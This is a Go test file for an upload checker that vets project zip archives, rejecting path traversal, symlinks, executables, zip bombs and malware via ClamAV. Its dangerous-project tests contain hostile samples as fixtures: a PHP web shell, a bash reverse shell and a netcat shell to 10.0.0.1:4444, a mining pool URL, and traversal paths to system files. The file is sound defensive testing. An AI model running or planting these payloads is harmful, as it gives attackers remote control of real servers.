package projectzip

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

type file struct {
	name, content string
	mode          fs.FileMode
}

func zipOf(t *testing.T, files ...file) *os.File {
	t.Helper()
	out, err := os.Create(filepath.Join(t.TempDir(), "project.zip"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { out.Close() })
	w := zip.NewWriter(out)
	for _, f := range files {
		h := &zip.FileHeader{Name: f.name, Method: zip.Deflate}
		h.SetMode(max(f.mode, 0o644))
		part, err := w.CreateHeader(h)
		if err != nil {
			t.Fatal(err)
		}
		io.WriteString(part, f.content) //nolint:errcheck
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	return out
}

func check(t *testing.T, src *os.File, s Scanner) (Result, map[string]*tar.Header, []Problem) {
	t.Helper()
	var out bytes.Buffer
	result, err := Check(context.Background(), src, s, &out)
	var rejected *Rejected
	if errors.As(err, &rejected) {
		return result, nil, rejected.Problems
	}
	if err != nil {
		t.Fatal(err)
	}
	z, err := gzip.NewReader(&out)
	if err != nil {
		t.Fatal(err)
	}
	packed := map[string]*tar.Header{}
	for r := tar.NewReader(z); ; {
		h, err := r.Next()
		if err == io.EOF {
			return result, packed, nil
		}
		if err != nil {
			t.Fatal(err)
		}
		packed[h.Name] = h
	}
}

var index = file{name: "index.html", content: "<h1>Toko</h1>"}

func TestSafeProjects(t *testing.T) {
	for _, c := range []struct {
		name  string
		files []file
		kind  string
		want  []string
	}{
		{"static in a folder", []file{{name: "toko/"}, {name: "toko/index.html", content: "x"}, {name: "toko/img/a b.png", content: "\x89PNG"}},
			KindStatic, []string{"Dockerfile", "img/a b.png", "index.html"}},
		{"node", []file{{name: "package.json", content: `{"scripts":{"start":"node ."}}`}, {name: "node_modules/a/a.node", content: "\x7fELF"}, {name: ".git/HEAD"}, {name: ".env", content: "A=1"}},
			KindNode, []string{".env", "Dockerfile", "package.json"}},
		{"own Dockerfile", []file{{name: "a/Dockerfile", content: "FROM alpine"}, {name: "a/run.sh", mode: 0o755}, {name: "__MACOSX/a/._x"}},
			KindDocker, []string{"Dockerfile", "run.sh"}},
		{"harmless look-alikes", []file{index, {name: "a.txt", content: "MZ is how it starts, and then a lot more text follows until it is long enough"},
			{name: "wait.sh", content: "timeout 1 bash -c '</dev/tcp/db/3306'"}, {name: "p.docx", content: "PK\x03\x04"}, {name: "b.js", content: "eval(code); nc -z db 3306"}},
			KindStatic, []string{"Dockerfile", "a.txt", "b.js", "index.html", "p.docx", "wait.sh"}},
	} {
		result, packed, problems := check(t, zipOf(t, c.files...), nil)
		names := []string{}
		for n := range packed {
			names = append(names, n)
		}
		slices.Sort(names)
		if problems != nil || result.Kind != c.kind || !slices.Equal(names, c.want) {
			t.Errorf("%s: got %s %q, problems %v", c.name, result.Kind, names, problems)
		}
		if h := packed["run.sh"]; h != nil && h.Mode != 0o755 {
			t.Errorf("%s: the script lost its mode: %o", c.name, h.Mode)
		}
	}
}

func TestDangerousProjects(t *testing.T) {
	windows := "MZ" + strings.Repeat("\x00", 58) + "\x40\x00\x00\x00PE\x00\x00"
	for _, c := range []struct {
		code string
		file file
	}{
		{UnsafePath, file{name: "../../etc/cron.d/x"}},
		{UnsafePath, file{name: "/etc/passwd"}},
		{UnsafePath, file{name: `..\evil.txt`}},
		{UnsafePath, file{name: "a/./b"}},
		{UnsafePath, file{name: "a\nb"}},
		{SpecialFile, file{name: "link", content: "/etc/shadow", mode: fs.ModeSymlink | 0o777}},
		{SpecialFile, file{name: "disk", mode: fs.ModeDevice | 0o666}},
		{Duplicate, file{name: "index.html", content: "other"}},
		{Duplicate, file{name: "index.html/x", content: "other"}},
		{Program, file{name: "setup.exe", content: "text"}},
		{Program, file{name: "photo.jpg", content: windows}},
		{Program, file{name: "tool", content: "\x7fELF\x02"}},
		{Archive, file{name: "more.zip", content: "x"}},
		{Archive, file{name: "photo.png", content: "PK\x03\x04"}},
		{Suspicious, file{name: "a.php", content: "<?php @eval( base64_decode($_POST['x']));"}},
		{Suspicious, file{name: "a.sh", content: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}},
		{Suspicious, file{name: "a.py", content: "os.system('nc 10.0.0.1 4444 -e /bin/sh')"}},
		{Suspicious, file{name: "cfg.json", content: `{"url":"stratum+tcp://pool:3333"}`}},
		{FileTooLarge, file{name: "big.txt", content: strings.Repeat("0", maxFile+1)}},
	} {
		_, _, problems := check(t, zipOf(t, index, c.file), nil)
		if len(problems) != 1 || problems[0].Code != c.code {
			t.Errorf("%q: got %v, want %s", c.file.name, problems, c.code)
		}
	}
}

func TestWholeZipProblems(t *testing.T) {
	encrypted := zipOf(t, index)
	raw, _ := os.ReadFile(encrypted.Name())
	raw[bytes.Index(raw, []byte("PK\x01\x02"))+8] |= 1
	encrypted.WriteAt(raw, 0) //nolint:errcheck
	bomb := []file{index}
	for i := range 11 {
		bomb = append(bomb, file{name: fmt.Sprintf("%d.txt", i), content: strings.Repeat("0", maxFile)})
	}
	many := []file{index}
	for i := range maxFiles {
		many = append(many, file{name: fmt.Sprintf("%d", i)})
	}
	noZip := filepath.Join(t.TempDir(), "x.zip")
	os.WriteFile(noZip, []byte("hello"), 0o600) //nolint:errcheck
	text, _ := os.Open(noZip)
	defer text.Close()
	for _, c := range []struct {
		code string
		src  *os.File
	}{
		{NotAZip, text},
		{Encrypted, encrypted},
		{TooLarge, zipOf(t, bomb...)},
		{TooManyFiles, zipOf(t, many...)},
		{NoProject, zipOf(t)},
		{NoProject, zipOf(t, file{name: "main.rs"})},
		{NoStartScript, zipOf(t, file{name: "package.json", content: `{"scripts":{"test":"jest"}}`})},
		{NoStartScript, zipOf(t, file{name: "requirements.txt"}, file{name: "readme.py"})},
	} {
		if _, _, problems := check(t, c.src, nil); len(problems) != 1 || problems[0].Code != c.code {
			t.Errorf("got %v, want %s", problems, c.code)
		}
	}
}

type brokenScanner struct{}

func (brokenScanner) Open(context.Context) (Scan, error)   { return brokenScanner{}, nil }
func (brokenScanner) Check(content []byte) (string, error) { return "", errors.New("down") }
func (brokenScanner) Close() error                         { return nil }

func TestNothingPassesWithoutItsScan(t *testing.T) {
	_, err := Check(context.Background(), zipOf(t, index), brokenScanner{}, io.Discard)
	var rejected *Rejected
	if err == nil || errors.As(err, &rejected) {
		t.Fatalf("a failed scan must be an error of its own, got %v", err)
	}
}

// TestClamAV needs a clamd server at TEST_CLAMAV_ADDR.
func TestClamAV(t *testing.T) {
	addr := os.Getenv("TEST_CLAMAV_ADDR")
	if addr == "" {
		t.Skip("TEST_CLAMAV_ADDR is not set")
	}
	s, err := ClamAV{addr}.Open(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	eicar := `X5O!P%@AP[4\PZX54(P^)7CC)7}$` + `EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`
	for i, want := range []bool{false, true, false} {
		content := "clean"
		if want {
			content = eicar
		}
		name, err := s.Check([]byte(content))
		if err != nil || (name != "") != want {
			t.Fatalf("file %d: got %q, %v", i, name, err)
		}
	}
	// The largest file that is accepted must fit the scanner's limits.
	if name, err := s.Check(bytes.Repeat([]byte("a "), maxFile/2)); err != nil || name != "" {
		t.Fatalf("large file: got %q, %v", name, err)
	}
}

func openZip(t *testing.T, f *os.File) []*zip.File {
	t.Helper()
	info, _ := f.Stat()
	r, err := zip.NewReader(f, info.Size())
	if err != nil {
		t.Fatal(err)
	}
	return r.File
}
